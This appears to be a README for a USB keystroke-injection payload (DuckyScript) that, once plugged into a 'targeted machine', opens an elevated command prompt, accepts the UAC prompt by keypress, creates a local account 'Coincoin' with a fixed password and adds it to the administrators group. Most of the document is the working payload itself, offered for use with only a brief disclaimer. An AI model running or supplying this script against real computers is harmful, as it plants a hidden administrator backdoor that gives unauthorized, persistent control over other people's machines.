This script does the following:
1. Open a command prompt as administrator
2. Create a user called with the following credentials:

    **Username**: Coincoin 

    **Password**: coincoin123

3. Add the user to the administrators of the machine
4. Close the command prompt

Please read the description in the script.

```
REM Author      : https://github.com/TheTeasel
REM Description : Create user with administrator privileges
REM             : You may want to change the DELAY depending on the speed of the targeted machine
REM             PLEASE DO NOT USE THIS SCRIPT FOR HARMFUL PURPOSES
DELAY 1000
REM Open Windows cmd as administrator
GUI r
DELAY 500
STRING powershell Start-Process cmd -Verb runAs
ENTER
DELAY 1500
ALT o
REM Create user Coincoin with password coincoin123
DELAY 500
STRING net user /add Coincoin coincoin123
ENTER
REM Add user to administrators
DELAY 500
STRING net localgroup administrators Coincoin /add
ENTER
REM Close the cmd
DELAY 250
ALT F4
```